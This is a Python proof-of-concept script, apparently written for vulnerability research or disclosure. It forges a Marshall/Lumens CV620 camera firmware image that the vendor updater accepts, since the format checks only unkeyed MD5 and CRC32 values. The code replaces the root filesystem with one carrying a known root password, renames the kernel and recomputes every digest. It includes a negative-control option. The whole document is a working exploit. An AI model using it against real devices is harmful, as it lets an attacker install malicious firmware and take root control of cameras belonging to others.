#!/usr/bin/env python3
"""forge.py - build a tampered Marshall/Lumens CV620 "Master" firmware image that the
unmodified vendor updater (/opt/lumens/upgrade, verify function 0xb3ec) accepts.

Master image layout (0x78-byte header, then four sections):
  0x00 MD5(header[0x78] with bytes 0..15 zeroed)
  0x10 "VHB124\\0"            0x17 "2020/07/28 15/30\\0"
  0x28 4 x {MD5[16], size u32}   -> sizes at 0x38 / 0x4C / 0x60 / 0x74
  0x78 section 0 uboot-min, section 1 U-Boot, section 2 kernel uImage, section 3 rootfs (UBI)

The only integrity data in the whole format is these five MD5 values, and all of them
live inside the attacker-supplied file: there is no key and no signature anywhere
(CWE-347). So after changing payload bytes we simply recompute them.

What is changed in the payload:
  * rootfs   : UBI volume re-filled with poc.squashfs (vendor rootfs rebuilt by
               rebuild_rootfs.sh: /etc/passwd root password hash -> crypt('cv620'))
  * kernel   : uImage name "Linux-2.6.37_DM8127_CV620IP_TL1" -> "Linux-PoC-UNSIGNED-...",
               uImage HCRC/DCRC (plain CRC32 stored in the same header) recomputed
  * header   : section MD5s and header MD5 recomputed (unless --no-md5)

usage: forge.py <original.bin> <new-rootfs.squashfs> <out.bin> [--no-md5]
       --no-md5 : keep the stale vendor digests (negative control: must be rejected)
"""
import hashlib, importlib.util, os, struct, sys, zlib

UI_NAME = b'Linux-2.6.37_DM8127_CV620IP_TL1'
NEW_NAME = b'PoC-UNSIGNED-Linux-2.6.37_DM8127'   # 32 bytes: uImage name field


def load(name):
    here = os.path.dirname(os.path.abspath(__file__))
    spec = importlib.util.spec_from_file_location(name, os.path.join(here, name + '.py'))
    mod = importlib.util.module_from_spec(spec)
    spec.loader.exec_module(mod)
    return mod


def main():
    src, sqfs, dst = sys.argv[1:4]
    nomd5 = '--no-md5' in sys.argv
    d = bytearray(open(src, 'rb').read())
    hdr = bytes(d[:0x78])
    assert hdr[0x10:0x17] == b'VHB124\0', 'unexpected image header'
    off, secs = 0x78, []
    for i in range(4):
        size = struct.unpack_from('<I', hdr, 0x38 + 0x14 * i)[0]
        secs.append((off, size))
        off += size
    print('[*] vendor sections: ' + ', '.join('off=0x%X size=0x%X' % s for s in secs))

    # --- 1. rootfs: swap the SquashFS payload inside the UBI volume
    ubi = load('ubi_wrap')
    so, ss = secs[3]
    d[so:so + ss] = ubi.replace_bytes(bytes(d[so:so + ss]), open(sqfs, 'rb').read())

    # --- 2. kernel: uImage name and the header's own key-less CRC32 values
    ko, ks = secs[2]
    assert d[ko:ko + 4] == b'\x27\x05\x19\x56', 'uImage magic'
    assert d.find(UI_NAME, ko, ko + 0x40) == ko + 32, 'uImage name not where expected'
    assert len(NEW_NAME) == 32
    d[ko + 32:ko + 64] = NEW_NAME.ljust(32, b'\0')
    dcrc = zlib.crc32(bytes(d[ko + 64:ko + ks]))
    struct.pack_into('>I', d, ko + 8, dcrc)
    hcrc = zlib.crc32(bytes(d[ko:ko + 4]) + b'\0' * 4 + bytes(d[ko + 8:ko + 64]))
    struct.pack_into('>I', d, ko + 4, hcrc)
    print('[*] kernel: uImage name %r -> %r, HCRC=0x%08X DCRC=0x%08X' % (UI_NAME, NEW_NAME, hcrc, dcrc))

    # --- 3. the five embedded MD5 values (the only thing the updater verifies)
    def digests():
        return [bytes(d[:16]).hex()] + [bytes(d[0x28 + 0x14 * i:0x38 + 0x14 * i]).hex() for i in range(4)]
    names = ['header', 'uboot-min', 'uboot', 'kernel', 'filesystem']
    before = digests()
    if nomd5:
        print('[*] --no-md5: stale vendor digests kept (control image)')
    else:
        for i, (o, s) in enumerate(secs):
            d[0x28 + 0x14 * i:0x38 + 0x14 * i] = hashlib.md5(bytes(d[o:o + s])).digest()
        d[0:16] = b'\0' * 16
        d[0:16] = hashlib.md5(bytes(d[:0x78])).digest()
    after = digests()
    for nm, b, a in zip(names, before, after):
        print('    %-10s MD5  vendor %s  ->  forged %s  %s' % (nm, b, a, '' if b != a else '(unchanged)'))
    assert len(d) == len(open(src, 'rb').read()), 'image length changed'
    open(dst, 'wb').write(d)
    print('[+] wrote %s (%d bytes, sha256 %s)' % (os.path.basename(dst), len(d), hashlib.sha256(bytes(d)).hexdigest()))


main()
